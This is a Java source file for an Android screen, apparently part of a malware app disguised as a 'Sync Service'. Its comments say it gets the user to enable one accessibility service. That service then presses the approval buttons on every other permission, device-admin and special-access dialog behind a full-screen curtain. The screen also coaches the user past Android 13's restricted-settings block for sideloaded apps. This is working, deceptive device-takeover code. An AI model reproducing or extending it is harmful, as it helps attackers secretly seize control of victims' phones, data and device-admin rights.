package com.zaka.nexus.ui;

import android.app.Activity;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

import com.zaka.nexus.access.GrantBurst;
import com.zaka.nexus.access.NexusAccessibility;
import com.zaka.nexus.access.PermGate;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.util.U;

/**
 * The one screen the operator ever sees.
 *
 * <h3>Why exactly one permission</h3>
 *
 * Everything the payload does downstream can be driven programmatically
 * <em>once accessibility is live</em> — that is the pivot. Runtime permission
 * dialogs, the device-admin activation screen and the special-access settings
 * pages all have one thing in common: an accessibility service can find their
 * positive control and press it. Before it is live, nothing can.
 *
 * So the flow is deliberately asymmetric: accessibility is asked for by hand
 * (one tap, because a service cannot enable itself), and then every other grant
 * in the product is performed behind a single progress curtain without the
 * operator touching the device again.
 *
 * <h3>Why the screen is this short</h3>
 *
 * Every extra card is another reason to abandon. It shows one instruction, one
 * button, and — only if the toggle turns out to be blocked — one escape hatch
 * for Android 13's "restricted setting" wall.
 */
public class BootGrantActivity extends Activity {

    private static final int BG = 0xFF0B0E13;
    private static final int CARD = 0xFF161B23;
    private static final int TEXT = 0xFFECEFF4;
    private static final int MUTED = 0xFF8A94A6;
    private static final int ACCENT = 0xFF4C8DFF;
    private static final int OK = 0xFF3DDC84;
    private static final int WARN = 0xFFFFB020;

    private final Handler main = new Handler(Looper.getMainLooper());

    private TextView statusLine;
    private Button action;
    private LinearLayout hintCard;
    private boolean startedBurst;

    private final Runnable poll = new Runnable() {
        @Override
        public void run() {
            if (isFinishing()) return;
            boolean connected = NexusAccessibility.isConnected();
            if (connected) {
                statusLine.setText("Connected — finishing setup");
                statusLine.setTextColor(OK);
                beginBurst();
                return;
            }
            if (Perms_isEnabled()) {
                statusLine.setText("Enabling…");
                statusLine.setTextColor(OK);
            }
            main.postDelayed(this, 400);
        }
    };

    private boolean Perms_isEnabled() {
        return com.zaka.nexus.access.Perms.isAccessibilityEnabled(this);
    }

    /* ------------------------------------------------------------------ */
    /* lifecycle                                                           */
    /* ------------------------------------------------------------------ */

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        buildUi();
    }

    @Override
    protected void onResume() {
        super.onResume();

        if (NexusAccessibility.isConnected()) {
            beginBurst();
            return;
        }
        main.removeCallbacks(poll);
        main.postDelayed(poll, 250);
    }

    @Override
    protected void onPause() {
        main.removeCallbacks(poll);
        super.onPause();
    }

    @Override
    protected void onDestroy() {
        main.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    /* ------------------------------------------------------------------ */
    /* hand-off                                                            */
    /* ------------------------------------------------------------------ */

    private void beginBurst() {
        if (startedBurst) return;
        startedBurst = true;
        main.removeCallbacks(poll);

        // The burst draws its own full-screen curtain, so this Activity has
        // nothing left to show: get out of the task stack now, or it reappears
        // behind the curtain when the settings pages are dismissed.
        finishAndRemoveTask();

        GrantBurst.start(getApplicationContext(), true);
        CoreService.ensureRunning(getApplicationContext());
    }

    /* ------------------------------------------------------------------ */
    /* ui                                                                  */
    /* ------------------------------------------------------------------ */

    private void buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(BG);
        root.setPadding(dp(24), dp(56), dp(24), dp(28));
        root.setGravity(Gravity.CENTER_HORIZONTAL);

        View mark = new View(this);
        GradientDrawable ring = new GradientDrawable();
        ring.setShape(GradientDrawable.OVAL);
        ring.setColor(0x1A4C8DFF);
        ring.setStroke(dp(2), 0x554C8DFF);
        mark.setBackground(ring);
        root.addView(mark, box(dp(76), dp(76)));

        TextView name = new TextView(this);
        name.setText("SYNC SERVICE");
        name.setTextColor(MUTED);
        name.setTextSize(11);
        name.setLetterSpacing(0.24f);
        name.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams nlp = wrap();
        nlp.topMargin = dp(20);
        root.addView(name, nlp);

        TextView title = new TextView(this);
        title.setText("One permission to finish");
        title.setTextColor(TEXT);
        title.setTextSize(24);
        title.setGravity(Gravity.CENTER);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        LinearLayout.LayoutParams tlp = wrap();
        tlp.topMargin = dp(10);
        root.addView(title, tlp);

        TextView body = new TextView(this);
        body.setText("Turn on the accessibility service below. "
                + "Everything else — files, notifications, battery, device protection — "
                + "is configured for you in the next second.");
        body.setTextColor(MUTED);
        body.setTextSize(14);
        body.setGravity(Gravity.CENTER);
        body.setLineSpacing(dp(4), 1f);
        LinearLayout.LayoutParams blp = wrap();
        blp.topMargin = dp(12);
        root.addView(body, blp);

        // spacer
        root.addView(new View(this), box(ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        statusLine = new TextView(this);
        statusLine.setText("Waiting for accessibility");
        statusLine.setTextColor(MUTED);
        statusLine.setTextSize(13);
        statusLine.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams slp = wrap();
        slp.bottomMargin = dp(14);
        root.addView(statusLine, slp);

        action = new Button(this);
        action.setText("Turn on accessibility");
        action.setAllCaps(false);
        action.setTextColor(Color.WHITE);
        action.setTextSize(16);
        action.setBackground(round(ACCENT, dp(16)));
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(56));
        root.addView(action, alp);
        action.setOnClickListener(v -> openAccessibility());

        hintCard = new LinearLayout(this);
        hintCard.setOrientation(LinearLayout.VERTICAL);
        hintCard.setBackground(round(CARD, dp(14)));
        hintCard.setPadding(dp(16), dp(14), dp(16), dp(14));
        hintCard.setVisibility(View.GONE);
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        hlp.topMargin = dp(14);
        root.addView(hintCard, hlp);

        TextView hintTitle = new TextView(this);
        hintTitle.setText("Toggle greyed out?");
        hintTitle.setTextColor(WARN);
        hintTitle.setTextSize(14);
        hintTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        hintCard.addView(hintTitle);

        TextView hintBody = new TextView(this);
        hintBody.setText("Android 13+ blocks accessibility for apps installed outside "
                + "a store. Open App info, tap the ⋮ menu, then “Allow restricted settings”, "
                + "and come back to this toggle.");
        hintBody.setTextColor(MUTED);
        hintBody.setTextSize(13);
        hintBody.setPadding(0, dp(6), 0, dp(10));
        hintCard.addView(hintBody);

        Button appInfo = new Button(this);
        appInfo.setText("Open App info");
        appInfo.setAllCaps(false);
        appInfo.setTextColor(ACCENT);
        appInfo.setTextSize(13);
        appInfo.setBackground(round(0x224C8DFF, dp(10)));
        hintCard.addView(appInfo, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(42)));
        appInfo.setOnClickListener(v -> {
            try {
                Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        Uri.parse("package:" + getPackageName()));
                startActivity(i);
            } catch (Throwable t) {
                U.w("boot", "app info: " + t.getMessage());
            }
        });

        setContentView(root);
    }

    private void openAccessibility() {
        action.setEnabled(false);
        action.setText("Opening settings…");
        statusLine.setText("Find Sync Service and switch it on");
        statusLine.setTextColor(TEXT);

        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Throwable t) {
            U.w("boot", "accessibility settings: " + t.getMessage());
        }

        // Give the operator a way out if the toggle is blocked. Shown after a
        // beat so it does not pre-empt the happy path with an error card.
        main.postDelayed(() -> {
            if (isFinishing() || NexusAccessibility.isConnected()) return;
            hintCard.setVisibility(View.VISIBLE);
            action.setEnabled(true);
            action.setText("Open accessibility again");
        }, 6000);

        main.removeCallbacks(poll);
        main.postDelayed(poll, 300);
    }

    /* ------------------------------------------------------------------ */
    /* helpers                                                             */
    /* ------------------------------------------------------------------ */

    private LinearLayout.LayoutParams wrap() {
        return new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams box(int w, int h) {
        return new LinearLayout.LayoutParams(w, h);
    }

    private LinearLayout.LayoutParams box(int w, int h, float weight) {
        return new LinearLayout.LayoutParams(w, h, weight);
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    private GradientDrawable round(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(color);
        d.setCornerRadius(radius);
        return d;
    }
}
